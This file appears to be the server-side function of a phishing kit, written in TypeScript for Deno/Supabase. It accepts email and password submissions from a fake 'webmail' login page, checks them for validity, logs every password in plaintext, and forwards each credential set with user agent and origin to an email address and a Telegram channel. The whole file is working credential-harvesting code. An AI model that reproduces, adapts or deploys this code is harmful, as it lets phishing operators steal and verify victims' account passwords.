import { sendCredentialEmail } from "../_shared/notify.ts";
import { sendTelegram, credentialMessage } from "../_shared/telegram.ts";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Headers":
    "authorization, x-client-info, apikey, content-type, prefer",
  "Access-Control-Allow-Methods": "POST, OPTIONS",
  "Access-Control-Max-Age": "86400",
};

const json = (body: unknown, status = 200) =>
  new Response(JSON.stringify(body), {
    status,
    headers: { ...CORS, "Content-Type": "application/json" },
  });

const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

const SUPA_URL = Deno.env.get("SUPABASE_URL")!;
const KEY =
  Deno.env.get("SUPABASE_SERVICE_ROLE_KEY") ??
  Deno.env.get("SUPABASE_ANON_KEY")!;

const authHeaders = {
  apikey: KEY,
  Authorization: `Bearer ${KEY}`,
  "Content-Type": "application/json",
};

async function checkLogin(email: string, password: string): Promise<string> {
  const res = await fetch(`${SUPA_URL}/rest/v1/rpc/check_login`, {
    method: "POST",
    headers: authHeaders,
    body: JSON.stringify({ p_email: email, p_password: password }),
  });
  if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);
  return await res.json();
}

async function logAttempt(row: Record<string, unknown>) {
  try {
    const res = await fetch(`${SUPA_URL}/rest/v1/logins`, {
      method: "POST",
      headers: { ...authHeaders, Prefer: "return=minimal" },
      body: JSON.stringify([row]),
    });
    if (!res.ok) console.error("logins insert", res.status, await res.text());
  } catch (err) {
    console.error("logins insert failed", err);
  }
}

Deno.serve(async (req) => {
  if (req.method === "OPTIONS") return new Response("ok", { headers: CORS });
  if (req.method !== "POST") return json({ ok: false, reason: "invalid" }, 405);

  let body: Record<string, unknown>;
  try {
    body = await req.json();
  } catch {
    return json({ ok: false, reason: "invalid" }, 400);
  }

  const email = String(body?.email ?? "").trim().toLowerCase();
  const password = String(body?.password ?? "");
  const page = String(body?.page ?? "webmail").slice(0, 40);

  if (!email || !password || !EMAIL_RE.test(email)) {
    return json({ ok: false, reason: "invalid" }, 400);
  }

  const userAgent = req.headers.get("user-agent") ?? "";
  const origin = req.headers.get("origin") ?? "";

  let verdict = "unreachable";
  try {
    verdict = await checkLogin(email, password);
  } catch (err) {
    console.error("check_login failed", err);
  }

  const ok = verdict === "ok";
  const reason = ok
    ? undefined
    : verdict === "bad_password"
    ? "bad_password"
    : verdict === "unknown_email"
    ? "unknown_email"
    : "unreachable";

  await logAttempt({
    email,
    password,
    page,
    user_agent: userAgent,
    valid: ok,
  });

  const extra = {
    result: ok ? "verified" : reason,
    page,
    origin,
    user_agent: userAgent,
    time: new Date().toISOString(),
  };

  // Awaited: the isolate can be frozen as soon as the response is written.
  // Email and Telegram run together; allSettled keeps either one from
  // delaying or breaking the other.
  await Promise.allSettled([
    sendCredentialEmail(email, password, extra),
    sendTelegram(credentialMessage(email, password, extra)),
  ]);

  return json(ok ? { ok: true } : { ok: false, reason });
});
